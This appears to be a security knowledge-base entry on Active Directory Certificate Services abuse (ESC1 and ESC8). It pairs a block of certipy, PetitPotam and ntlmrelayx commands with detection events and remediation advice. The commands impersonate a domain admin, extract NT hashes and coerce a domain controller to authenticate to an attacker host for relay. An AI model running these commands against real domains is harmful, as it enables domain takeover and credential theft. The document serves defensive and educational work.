---
id: AD-ADCS-ESC1-ESC8
title: "AD CS Abuse \u2014 ESC1 Template & ESC8 Web Enrollment Relay"
category: active-directory
attack: ["T1649", "T1557", "T1187"]
platforms: ["windows", "linux", "ad", "network"]
tags: ["adcs", "certificates", "esc1", "esc8", "relay"]
tools: ["certipy", "certify", "impacket", "petitpotam"]
risk: high
---
# AD CS Abuse — ESC1 Template & ESC8 Web Enrollment Relay

> **ATT&CK:** T1649, T1557, T1187 · **Category:** Active Directory · **Platforms:** windows, linux, ad, network · **OPSEC risk:** high

## Overview

Active Directory Certificate Services misconfigurations let attackers obtain certificates that authenticate as privileged users, yielding their NT hash and a Kerberos TGT. ESC1: a certificate template that allows low-privileged enrollment, enables client authentication, and lets the requester supply an arbitrary Subject Alternative Name (ENROLLEE_SUPPLIES_SUBJECT) — so you request a cert as Domain Admin. ESC8: the CA's HTTP(S) web-enrollment endpoint accepts NTLM, so coercing a DC and relaying its authentication to the CA mints a DC certificate. Both are common, high-impact domain-compromise paths.

## Commands

```bash
# Enumerate CAs/templates and flag ESC1-ESC16 misconfigurations.
certipy find -u <USER>@<DOMAIN> -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable -stdout
# ESC1: request a client-auth cert specifying an arbitrary UPN (the victim).
certipy req -u <USER>@<DOMAIN> -p '<PASSWORD>' -dc-ip <DC_IP> -ca <CA_NAME> -template <VULN_TEMPLATE> -upn administrator@<DOMAIN>
# Authenticate with the issued cert (PKINIT) to get the victim's TGT and NT hash.
certipy auth -pfx administrator.pfx -dc-ip <DC_IP>
# ESC8: stand up an NTLM relay to the CA web-enrollment endpoint.
certipy relay -target 'http://<CA_HOST>/certsrv/certfnsh.asp' -template DomainController
# Coerce the DC to authenticate to the relay (also: Coercer, PrinterBug/dementor).
python3 PetitPotam.py -u <USER> -p '<PASSWORD>' <ATTACKER_IP> <DC_IP>
# Impacket alternative relay that captures a DC certificate for ESC8.
ntlmrelayx.py -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

## Detection & OPSEC

Certificate requests/issuance are logged on the CA as events 4886 (certificate requested) and 4887 (certificate issued), including the requester and the subject/SAN — an ESC1 abuse shows a low-privileged account receiving a cert whose SAN is a privileged user (a mismatch that is a strong indicator). Using the cert triggers a PKINIT TGT request, event 4768 with a Certificate Information field populated, for the impersonated account. ESC8 adds coercion traffic (inbound EFSRPC/MS-RPRN to the DC, outbound DC authentication to the attacker) and a DC certificate issued to a non-DC-driven request. Defender for Identity flags AD CS abuse and coercion.

## Remediation

Run Certipy/PSPKIAudit to inventory templates; for ESC1 remove ENROLLEE_SUPPLIES_SUBJECT from client-authentication templates (or require manager approval / authorized signatures) and tighten enrollment rights. For ESC8, disable NTLM on the CA web-enrollment endpoints, require HTTPS with Extended Protection for Authentication (EPA/channel binding), and remove the web-enrollment role if unused. Mitigate coercion (patch/disable Print Spooler on DCs, apply PetitPotam/EFSRPC mitigations, enforce SMB signing). Apply the May 2022 certificate-mapping hardening (KB5014754) so SANs cannot silently impersonate accounts. Monitor CA events 4886/4887 and alert on 4768 with certificate-based logon for privileged accounts.

## References

- https://attack.mitre.org/techniques/T1649/
- https://posts.specterops.io/certified-pre-owned-d95910965cd2
- https://github.com/ly4k/Certipy/wiki

